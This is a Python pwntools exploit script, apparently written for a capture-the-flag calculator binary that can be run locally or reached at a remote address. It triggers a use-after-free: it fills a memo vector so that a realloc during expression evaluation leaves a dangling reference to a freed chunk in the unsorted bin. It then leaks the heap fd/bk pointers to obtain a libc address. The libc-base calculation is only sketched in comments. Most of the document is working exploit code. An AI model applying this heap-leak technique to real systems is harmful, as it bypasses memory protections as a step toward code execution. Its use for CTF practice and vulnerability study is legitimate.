#!/usr/bin/env python3
"""
Unsorted bin leak via UAF - CORRECT APPROACH

Key insight: We need the realloc to happen DURING evalAtom, not in main().
- main() calls getMemo(full_expr) first
- If this causes realloc, evalAtom gets ref to already-reallocated vector
- We need size < cap so main's getMemo doesn't trigger realloc
- Then evalAtom's sub-expression getMemo triggers realloc

Setup: size=127, cap=128
- "99" at index 0
- 126 more entries (size=127, cap=128, one slot free)
- Input "77+99":
  - main: getMemo("77+99") adds at 127, size=128, cap=128 (no realloc)
  - evalAtom:
    - getMemo("99") -> 0, ref = memo_vec[0]
    - getMemo("77") -> new at 128, realloc cap 128->256
    - Old 128*16=0x800 chunk freed to UNSORTED BIN
    - ref now dangling in unsorted bin!
"""
from pwn import *

context.log_level = 'info'
context.arch = 'amd64'

def conn():
    if args.REMOTE:
        return remote('34.162.229.67', 5000)
    else:
        return process('./calc/chall')

def send_expr(p, expr):
    p.recvuntil(b'Enter expression (or quit): ')
    p.sendline(expr.encode() if isinstance(expr, str) else expr)
    line = p.recvline()
    if b'Result = ' in line:
        result = line.split(b'Result = ')[1].strip()
        try:
            return int(result.decode())
        except:
            return result.decode()
    return None

def to_unsigned_128(val):
    if val < 0:
        return val + (1 << 128)
    return val

def main():
    p = conn()

    log.info("=== Unsorted bin leak (correct approach) ===")

    # Step 1: Add "99" at index 0
    send_expr(p, "99")
    log.info("Added '99' at index 0")

    # Step 2: Fill to size=127, cap=128 (leave ONE slot free)
    log.info("Filling to 127 entries (leaving 1 slot for main's getMemo)...")
    for i in range(1, 127):
        send_expr(p, str(1000 + i))

    log.info("Vector: size=127, cap=128")

    # Step 3: Trigger UAF
    # "77+99" will:
    # - main: getMemo("77+99") -> adds at 127, size=128, cap=128 (NO REALLOC)
    # - evalAtom:
    #   - getMemo("99") returns 0, ref = memo_vec[0]
    #   - getMemo("77") -> adds at 128, triggers realloc cap 128->256
    #   - Old 0x800 chunk freed to unsorted bin!
    #   - ref now dangling, pointing to unsorted bin fd/bk

    log.info("Triggering UAF with '77+99'...")
    r = send_expr(p, "77+99")
    log.info(f"Result: {r}")

    if r is not None and r != 176:  # 77+99=176
        leaked = to_unsigned_128(r - 77)
        log.success(f"Leaked 128-bit: {hex(leaked)}")

        low_64 = leaked & ((1 << 64) - 1)
        high_64 = (leaked >> 64) & ((1 << 64) - 1)

        log.info(f"  fd: {hex(low_64)}")
        log.info(f"  bk: {hex(high_64)}")

        if low_64 > 0x7f0000000000:
            log.success("Got libc pointer!")
            # Calculate libc base
            # main_arena offset varies by libc version
            # For glibc 2.39, unsorted bin head is at main_arena+0x60
            # Need to find exact offset
        elif high_64 > 0x7f0000000000:
            log.success("Got libc pointer in bk!")
    else:
        log.warning(f"No UAF? Got expected {r}")

    p.close()

if __name__ == '__main__':
    main()
